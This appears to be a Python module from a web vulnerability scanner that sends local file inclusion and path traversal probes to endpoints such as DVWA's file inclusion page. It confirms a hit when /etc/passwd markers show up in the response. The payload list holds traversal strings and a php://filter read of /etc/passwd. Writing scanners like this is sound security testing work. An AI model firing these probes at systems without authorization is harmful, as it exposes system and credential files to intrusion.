"""Active LFI / path-traversal probes (DVWA fi/, classic page=../../ etc.)."""

from __future__ import annotations

from collections.abc import Awaitable, Callable
from typing import Any

from app.fuzzers.engine import FuzzEngine
from app.fuzzers.injection_targets import expand_injection_targets
from app.fuzzers.param_priority import should_skip_param, sort_param_names, url_injection_score
from app.scanners.http_client import ScopedHttpClient
from app.scanners.types import ScanFinding

OnScanProgress = Callable[[str, str, dict[str, Any]], Awaitable[None]]

LFI_PROBES: list[tuple[str, str]] = [
    ("../../../../../../etc/passwd", "unix passwd"),
    ("....//....//....//....//etc/passwd", "nested traversal"),
    ("/etc/passwd", "absolute passwd"),
    ("php://filter/convert.base64-encode/resource=../../../../etc/passwd", "php filter"),
]

PASSWD_MARKERS = ("root:x:", "root:!:", "daemon:x:", "www-data:")


async def attack_lfi(
    http: ScopedHttpClient,
    endpoints: list,
    *,
    on_progress: OnScanProgress | None = None,
    stop_check: Callable[[], bool] | None = None,
) -> list[ScanFinding]:
    findings: list[ScanFinding] = []
    targets = expand_injection_targets(endpoints)
    # Also synthesize fi/ page= targets from bare endpoints with empty params
    extra: list[Any] = []
    for ep in endpoints:
        url = str(getattr(ep, "url", "") or "")
        if "/fi" not in url.lower() and "lfi" not in url.lower() and "file" not in url.lower():
            continue
        forms = getattr(ep, "forms", None) or []
        params = dict(getattr(ep, "parameters", None) or {})
        if not params and not forms:
            # DVWA File Inclusion uses ?page=
            class _T:
                pass

            t = _T()
            t.url = url.rstrip("/") + "/"
            t.method = "GET"
            t.parameters = {"page": "include.php"}
            extra.append(t)
    ordered = sorted(
        [*targets, *extra],
        key=lambda t: (-url_injection_score(getattr(t, "url", "")), getattr(t, "url", "")),
    )[:25]
    tested = 0
    max_tests = 30

    for target in ordered:
        if tested >= max_tests or (stop_check and stop_check()):
            break
        params = dict(target.parameters)
        # Prefer file-ish params
        names = sort_param_names(list(params.keys()))
        file_first = [n for n in names if any(x in n.lower() for x in ("page", "file", "path", "include", "doc"))]
        ordered_names = file_first or names
        ep_url = target.url
        ep_method = getattr(target, "method", "GET") or "GET"

        for param_name in ordered_names[:2]:
            if tested >= max_tests or (stop_check and stop_check()):
                break
            if should_skip_param(param_name):
                continue
            for payload, label in LFI_PROBES:
                if stop_check and stop_check():
                    return findings
                tested += 1
                if on_progress:
                    await on_progress(
                        "lfi",
                        f"LFI probe «{label}» → `{param_name}` @ {ep_url[:80]}",
                        {
                            "reasoning": f"Payload: {payload[:80]}",
                            "parameter": param_name,
                            "probe": label,
                            "url": ep_url,
                            "method": ep_method,
                        },
                    )
                test_params = dict(params)
                test_params[param_name] = payload
                try:
                    if str(ep_method).upper() == "GET":
                        resp = await http.get(FuzzEngine._build_url(ep_url, test_params))
                    else:
                        resp = await http.post(ep_url, data=test_params)
                except Exception:
                    continue
                body = resp.text or ""
                if not any(m in body for m in PASSWD_MARKERS):
                    continue
                from app.knowledge.proof_exploit import attach_proof_fields, extract_passwd_proof

                poe = extract_passwd_proof(body) or "passwd file markers in response"
                ev = attach_proof_fields(
                    {
                        "attack_type": "lfi_active",
                        "url": ep_url,
                        "method": ep_method,
                        "parameter": param_name,
                        "payload": payload,
                        "probe": label,
                        "status": resp.status_code,
                        "proof": "passwd file markers in response",
                        "response_preview": body[:400],
                        "confirmed": True,
                    },
                    proof_of_exploit=poe,
                )
                findings.append(
                    ScanFinding(
                        title=f"LFI / path traversal confirmed ({label}) in {param_name}",
                        category="lfi",
                        severity="high",
                        description=(
                            f"Active LFI probe '{label}' on '{param_name}' at {ep_url} "
                            f"returned /etc/passwd markers. Proof: {poe}"
                        ),
                        evidence=ev,
                        reproduction_steps=[
                            f"{ep_method} {ep_url}",
                            f"Set {param_name}={payload}",
                        ],
                        confirmed=True,
                    )
                )
                break
    return findings
